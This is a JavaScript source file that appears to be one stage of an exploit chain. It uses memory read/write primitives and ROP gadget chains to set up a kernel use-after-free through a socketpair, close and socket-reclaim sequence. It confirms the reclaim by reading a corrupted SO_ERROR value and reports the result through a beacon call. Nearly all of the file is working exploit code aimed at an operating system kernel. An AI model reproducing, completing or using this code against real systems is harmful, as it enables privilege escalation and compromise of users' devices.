// probe247 — deterministic reclaim check.
// socketpair A,B -> link24(A,B) -> register A -> close B
//   -> C = socket(AF_UNIX)     (should reuse B's freed socket address)
//   -> notify                  (writes 0xa5 to A->so_peer+0x76 == C.so_error)
//   -> getsockopt(C, SOL_SOCKET, SO_ERROR)   (165 if reclaim worked)
const P247_IFX = 1;
const P247_SOL_SOCKET = 0xffff;
const P247_SO_ERROR = 0x1007;
let P247_pair, P247_msg, P247_cfdslot, P247_out, P247_lenp, P247_slot_ret;
function poc_prepare() {
  P247_pair = malloc(16);
  for (let i = 0; i < 16; i++) write8(P247_pair + i, 0);
  write32(P247_pair + 8, 0xffffffff);
  P247_msg = malloc(8);
  for (let i = 0; i < 8; i++) write8(P247_msg + i, 0);
  P247_cfdslot = malloc(8);
  write32(P247_cfdslot, 0xdeadbeef); write32(P247_cfdslot + 4, 0xdeadbeef);
  P247_out = malloc(8);
  for (let i = 0; i < 8; i++) write8(P247_out + i, 0);
  P247_lenp = malloc(8);
  write32(P247_lenp, 4); write32(P247_lenp + 4, 0);
  P247_slot_ret = malloc(8);
  write32(P247_slot_ret, 0xdeadbeef); write32(P247_slot_ret + 4, 0xdeadbeef);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const T = native_context.targets;
  const b = Number(T.errno_fn) - OFFSETS.lk_errno;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const NLC = b + 0x1d570;
  const SP = b + 0x1cb00;
  const CLOSE = b + 0x1c500;
  const calls = [];
  calls.push({ address: SP, args: [1, 1, 0, P247_pair], tag: 'sp' });
  calls.push({ address: NLC, args: [-1, 0x20000024, P247_pair, 12], tag: 'link' });
  calls.push({ address: NLC, args: [P247_IFX, 0x20000003, P247_pair + 4, 8], tag: 'reg' });
  calls.push({ raw: [T.pop_rdi, P247_pair, MOV_EDI, CLOSE], tag: 'closeB' });
  // C = socket(AF_UNIX, SOCK_STREAM, 0), store fd
  calls.push({ raw: [T.pop_rax, 97, T.pop_rdi, 1, T.pop_rsi, 1, T.pop_rdx, 0, T.syscall_wrapper, T.pop_rdi, P247_cfdslot, T.store_rax], tag: 'sockC' });
  calls.push({ address: NLC, args: [P247_IFX, 0x20000010, P247_msg, 4], tag: 'ntf' });
  // getsockopt(C, SOL_SOCKET, SO_ERROR, out, lenp), store return
  calls.push({ raw: [T.pop_rdi, P247_cfdslot, MOV_EDI, T.pop_rsi, P247_SOL_SOCKET, T.pop_rdx, P247_SO_ERROR, T.pop_rcx, P247_out, T.pop_r8, P247_lenp, T.pop_rax, 118, T.syscall_wrapper, T.pop_rdi, P247_slot_ret, T.store_rax], tag: 'soerr' });
  calls.push({ address: NLC, args: [P247_IFX, 0x20000007, P247_pair + 4, 8], tag: 'unreg' });
  calls.push({ address: T.errno_fn, args: [], tag: 'errno' });
  return calls;
}
function poc_done() { return true; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (x) => stage_view.getUint32(x - base, true);
  beacon('P247', `pair=${g(P247_pair)},${g(P247_pair + 4)}|c=0x${g(P247_cfdslot).toString(16)}|soerr=0x${g(P247_out).toString(16)}|ret=0x${g(P247_slot_ret).toString(16)}`);
}
